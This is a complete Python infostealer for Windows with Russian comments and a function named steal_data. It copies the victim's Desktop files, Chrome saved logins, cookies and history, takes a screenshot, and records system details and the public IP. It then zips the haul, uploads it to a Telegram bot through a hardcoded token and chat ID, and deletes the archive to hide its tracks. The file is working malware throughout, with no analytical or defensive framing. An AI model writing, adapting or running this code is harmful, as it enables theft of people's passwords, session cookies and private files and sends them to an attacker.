import os
import shutil
import zipfile
import platform
import json
import requests
import time
import subprocess
from datetime import datetime

# ====== ТВОИ ДАННЫЕ ======
BOT_TOKEN = "8915977566:AAEMRu1ZUhxemDPCTELJSkCc4-Q5mm6yKJg"
CHAT_ID = "7001578100"

# ====== ФУНКЦИЯ ОТПРАВКИ ======
def send_file(file_path):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    with open(file_path, 'rb') as f:
        files = {'document': f}
        data = {'chat_id': CHAT_ID}
        try:
            requests.post(url, files=files, data=data, timeout=30)
        except Exception as e:
            print("Ошибка отправки:", e)

# ====== СБОР ДАННЫХ ======
def steal_data():
    output_dir = os.path.join(os.environ['USERPROFILE'], "Desktop", "StolenData")
    os.makedirs(output_dir, exist_ok=True)

    # 1. Файлы с рабочего стола
    desktop = os.path.join(os.environ['USERPROFILE'], "Desktop")
    for item in os.listdir(desktop):
        item_path = os.path.join(desktop, item)
        if os.path.isfile(item_path):
            try:
                shutil.copy2(item_path, output_dir)
            except:
                pass

    # 2. Куки и пароли Chrome
    chrome_path = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Google", "Chrome", "User Data", "Default")
    if os.path.exists(chrome_path):
        for file in ["Login Data", "Cookies", "History"]:
            src = os.path.join(chrome_path, file)
            if os.path.exists(src):
                try:
                    shutil.copy2(src, output_dir)
                except:
                    pass

    # 3. Скриншот (если есть PIL)
    try:
        from PIL import ImageGrab
        img = ImageGrab.grab()
        img.save(os.path.join(output_dir, "screenshot.png"))
    except:
        pass

    # 4. Системная информация
    info = {
        "computer": os.getenv('COMPUTERNAME'),
        "user": os.getenv('USERNAME'),
        "os": platform.platform(),
        "time": str(datetime.now()),
        "ip": requests.get('https://api.ipify.org', timeout=5).text if requests else "unknown"
    }
    with open(os.path.join(output_dir, "sysinfo.json"), "w", encoding='utf-8') as f:
        json.dump(info, f, indent=2)

    # 5. Архив
    zip_name = os.path.join(os.environ['USERPROFILE'], "Desktop", "collected_data.zip")
    with zipfile.ZipFile(zip_name, "w") as zipf:
        for root, _, files in os.walk(output_dir):
            for file in files:
                zipf.write(os.path.join(root, file), file)

    shutil.rmtree(output_dir)
    return zip_name

# ====== ЗАПУСК ======
if __name__ == "__main__":
    archive = steal_data()
    send_file(archive)
    time.sleep(2)
    try:
        os.remove(archive)
    except:
        pass
    print("Готово")